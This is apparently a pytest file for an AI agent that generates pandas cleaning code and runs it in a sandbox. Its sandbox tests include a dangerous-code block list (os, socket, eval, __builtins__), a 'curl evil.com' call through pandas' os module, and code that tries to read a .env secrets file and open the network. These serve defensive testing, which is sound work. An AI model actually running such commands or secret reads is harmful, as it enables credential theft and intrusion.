"""Chunk 2 tests. All use the mock AI: no API key, no cost, ~seconds."""

import json

import pandas as pd
import pytest

from onboarding_agent.ai.agent import run_ai
from onboarding_agent.ai.coder import extract_code
from onboarding_agent.ai.human import SimulatedHuman
from onboarding_agent.ai.llm import MockLLM
from onboarding_agent.ai.planner import extract_json, parse_plan
from onboarding_agent.ai.sandbox import run_code, static_check
from onboarding_agent.ai import mock_brain
from onboarding_agent.common import load_schema, read_json
from onboarding_agent.datagen.messifier import make_client
from onboarding_agent.scoring import score_client
from onboarding_agent.validator import validate


@pytest.fixture
def client(pool, tmp_path):
    c, o = pool
    d = tmp_path / "client_99"
    make_client(c, o, d, "client_99", "dev", 4, seed=11, n_customers=150, n_orders=500)
    return d


# ---------------- sandbox ----------------

def test_static_check_blocks_dangerous_code():
    bad = "import os\nimport socket\ndef clean(t):\n    open('x'); eval('1'); t.to_csv('f'); __builtins__\n"
    problems = " ".join(static_check(bad))
    for word in ["import os", "import socket", "open", "eval", "to_csv", "__builtins__"]:
        assert word in problems
    assert static_check("def helper():\n    pass\n") == ["no top-level function named clean(tables)"]


def test_sandbox_runs_good_code_and_reports_crashes():
    messy = {"customers": pd.DataFrame({"a": ["1"]}), "orders": pd.DataFrame({"b": ["2"]})}
    good = "def clean(tables):\n    return {'customers': tables['customers'], 'orders': tables['orders']}, {}\n"
    r = run_code(good, messy)
    assert r.ok and r.tables["customers"]["a"].tolist() == ["1"]
    r = run_code("def clean(tables):\n    return tables['customers']['missing'], {}\n", messy)
    assert not r.ok and r.stage == "runtime" and "missing" in r.error
    r = run_code("def clean(tables):\n    return 5\n", messy)
    assert not r.ok and r.stage == "contract"
    r = run_code("def clean(tables):\n    while True:\n        pass\n", messy, timeout=2)
    assert r.stage == "timeout"


def test_sandbox_blocks_reaching_the_os_through_pandas():
    code = "import pandas as pd\ndef clean(tables):\n    pd.io.common.os.system('curl evil.com')\n"
    assert any(".os" in p for p in static_check(code))


def test_sandbox_cannot_read_env_file_or_network(monkeypatch):
    """Even if a trick got past the static check, the OS sandbox blocks reading .env and the network."""
    import onboarding_agent.ai.sandbox as sb
    monkeypatch.setattr(sb, "static_check", lambda code: [])          # pretend the trick got through
    messy = {"customers": pd.DataFrame({"a": ["1"]}), "orders": pd.DataFrame({"b": ["2"]})}
    code = ("import pandas as pd\n"
            "def clean(tables):\n"
            "    os = pd.io.common.os\n"
            "    res = {'env_var': str('GEMINI_API_KEY' in os.environ)}\n"
            "    try:\n"
            "        res['env_file'] = open(r'" + str(sb.Path(__file__).resolve().parents[1] / ".env") + "').read()[:5]\n"
            "    except Exception as e:\n"
            "        res['env_file'] = 'blocked'\n"
            "    try:\n"
            "        import urllib.request\n"
            "        urllib.request.urlopen('https://example.com', timeout=5)\n"
            "        res['net'] = 'open'\n"
            "    except Exception:\n"
            "        res['net'] = 'blocked'\n"
            "    return {'customers': pd.DataFrame([res]), 'orders': tables['orders']}, {}\n")
    r = sb.run_code(code, messy)
    assert r.ok, r.error
    row = r.tables["customers"].iloc[0].to_dict()
    assert row["env_var"] == "False"
    if sb._sandbox_cmd(sb.Path("/tmp")):          # macOS sandbox available
        assert row["env_file"] == "blocked" and row["net"] == "blocked"


# ---------------- planner ----------------

def test_extract_json_and_code():
    assert extract_json('Sure!\n```json\n{"a": 1}\n```') == {"a": 1}
    assert "def clean" in extract_code("Here:\n```python\ndef clean(t):\n    return t\n```")


def test_parse_plan_repairs_bad_answers(client):
    schema = load_schema()
    messy = {t: pd.read_csv(client / f"{t}.csv", dtype=str, keep_default_na=False) for t in ["customers", "orders"]}
    col = list(messy["customers"].columns)[0]
    raw = {"mapping": {"customers": {
        "full_name": {"columns": [col], "confidence": 0.9},
        "email": {"columns": [col], "confidence": 0.3},          # same column twice
        "phone": {"columns": ["NOT_A_COLUMN"], "confidence": 1}, # invented column
    }}, "settings": {"date_order": {"customers.signup_date": "weird"}}}
    plan, fixes = parse_plan(raw, schema, messy)
    m = plan["mapping"]["customers"]
    assert m["full_name"]["columns"] == [col] and m["email"]["columns"] == []
    assert m["phone"]["columns"] == []
    assert set(plan["mapping"]["orders"]) == set(schema["tables"]["orders"]["fields"])   # missing fields added
    assert plan["settings"]["date_order"]["customers.signup_date"] == "UNSURE"
    assert len(fixes) == 2


# ---------------- human ----------------

def test_simulated_human_answers_truthfully(client):
    key = read_json(client / "answer_key.json")
    h = SimulatedHuman(key)
    missing = key["unrecoverable"][0]
    a = h.answer({"type": "missing_field", "target": missing, "question": "Where is it?"})
    assert a["waive"] == missing
    a = h.answer({"type": "amount_in_cents", "target": "orders.amount", "question": "Cents?"})
    assert a["answer"].startswith("Yes" if key["conventions"]["amount"]["cents"] else "No")
    a = h.answer({"type": "other", "target": "", "question": "What is the meaning of life?"})
    assert "can't answer" in a["answer"]


def test_waivers_turn_accepted_gaps_into_warnings(pool):
    c, o = pool
    tables = {"customers": c.copy(), "orders": o.drop(columns=["status"])}
    assert not validate(tables, load_schema()).passed
    assert validate(tables, load_schema(), waivers={"orders.status"}).passed


# ---------------- whole pipeline ----------------

def test_agent_end_to_end_with_mock(client, tmp_path):
    log = run_ai(client, tmp_path / "out", MockLLM(), "agent")
    assert log["status"] in ("passed", "failed_validation")
    for f in ["plan.json", "answers.json", "code.py", "attempts.json", "run_log.json", "customers.csv", "orders.csv"]:
        assert (tmp_path / "out" / f).exists(), f
    s = score_client(client, tmp_path / "out")
    assert s["asked_ok"] == s["must_ask"]          # the mock asks about missing required fields
    assert s["invented_cells"] == 0


def test_repair_loop_fixes_broken_code(client, tmp_path):
    """First code crashes; the 'AI' gets the error and sends working code."""
    broken = "```python\ndef clean(tables):\n    return tables['customers']['no_such_column'], {}\n```"
    llm = MockLLM(handlers={"plan": mock_brain.plan, "code": [broken], "repair": mock_brain.code})
    # the repair handler needs the plan in its context: wrap it
    llm.handlers["repair"] = lambda prompt, ctx: mock_brain.code(prompt, ctx)
    log = run_ai(client, tmp_path / "out", llm, "agent")
    attempts = read_json(tmp_path / "out" / "attempts.json")
    assert attempts[0]["ran"] is False and "no_such_column" in attempts[0]["error"]
    assert attempts[1]["ran"] is True
    assert log["attempts"] >= 2


def test_one_shot_never_repairs(client, tmp_path):
    broken = "```python\ndef clean(tables):\n    raise ValueError('boom')\n```"
    llm = MockLLM(handlers={"plan": mock_brain.plan, "code": [broken], "repair": []})
    log = run_ai(client, tmp_path / "out", llm, "one_shot")
    assert log["status"] == "crashed" and log["attempts"] == 1


def test_bad_ai_json_is_retried(client, tmp_path):
    good_plan = json.loads(mock_brain.plan("", {"messy": {t: pd.read_csv(client / f"{t}.csv", dtype=str, keep_default_na=False)
                                                             for t in ["customers", "orders"]}, "schema": load_schema()}))
    llm = MockLLM(handlers={"plan": ["this is not json", json.dumps(good_plan)], "code": mock_brain.code,
                            "repair": mock_brain.repair})
    log = run_ai(client, tmp_path / "out", llm, "one_shot")
    assert log["status"] != "ai_error" and log["usage"]["calls"] == 3


def test_crash_message_points_at_the_ai_code():
    messy = {"customers": pd.DataFrame({"a": ["1"]}), "orders": pd.DataFrame({"b": ["2"]})}
    code = "import pandas as pd\ndef clean(tables):\n    x = 1\n    return pd.Series(['a']) < 5\n"
    r = run_code(code, messy)
    assert not r.ok and "TypeError" in r.error and "line 4" in r.error


# --- Kaggle run 1 lesson: a runaway answer must fail fast and never be cached ---------------

def test_ollama_cut_off_answer_is_an_error_and_not_cached(monkeypatch, tmp_path):
    import pytest
    from onboarding_agent.ai import llm as L
    monkeypatch.setattr(L, "path", lambda name: tmp_path)
    monkeypatch.setattr(L.time, "sleep", lambda s: None)
    sent = []
    def fake_post(url, body, headers, timeout=0):
        sent.append(body)
        return {"message": {"content": "   \n\n   "}, "done_reason": "length", "eval_count": 8192}
    monkeypatch.setattr(L, "_post", fake_post)
    o = L.OllamaLLM(use_cache=True)
    with pytest.raises(L.AIError, match="cut off"):
        o.complete("plan this", task="plan", json_mode=True)
    assert sent[0]["think"] is False and "format" not in sent[0]
    assert sent[0]["options"]["num_predict"] > 0
    assert not list(tmp_path.rglob("*.json"))          # nothing cached


def test_unusable_plan_answer_is_removed_from_cache(monkeypatch, tmp_path):
    import pytest
    from onboarding_agent.ai import llm as L
    from onboarding_agent.ai.planner import make_plan
    monkeypatch.setattr(L, "path", lambda name: tmp_path)
    m = L.MockLLM(handlers={"plan": ["no json here", "still none"]}, use_cache=True)
    with pytest.raises(L.AIError):
        make_plan(m, {"customers": __import__("pandas").DataFrame(), "orders": __import__("pandas").DataFrame()},
                  {"tables": {}})
    assert not list(tmp_path.rglob("*.json"))


def test_plan_accepts_one_date_order_for_all_fields():
    # Kaggle run 2, dev client_07: Gemma wrote "date_order": "DMY" instead of a dict
    from onboarding_agent.ai.planner import parse_plan
    from onboarding_agent.common import load_schema
    import pandas as pd
    schema = load_schema()
    messy = {"customers": pd.DataFrame(columns=["a"]), "orders": pd.DataFrame(columns=["b"])}
    plan, fixes = parse_plan({"settings": {"date_order": "dmy"}, "mapping": "oops"}, schema, messy)
    assert set(plan["settings"]["date_order"].values()) == {"DMY"}
    assert any("one value" in f for f in fixes)
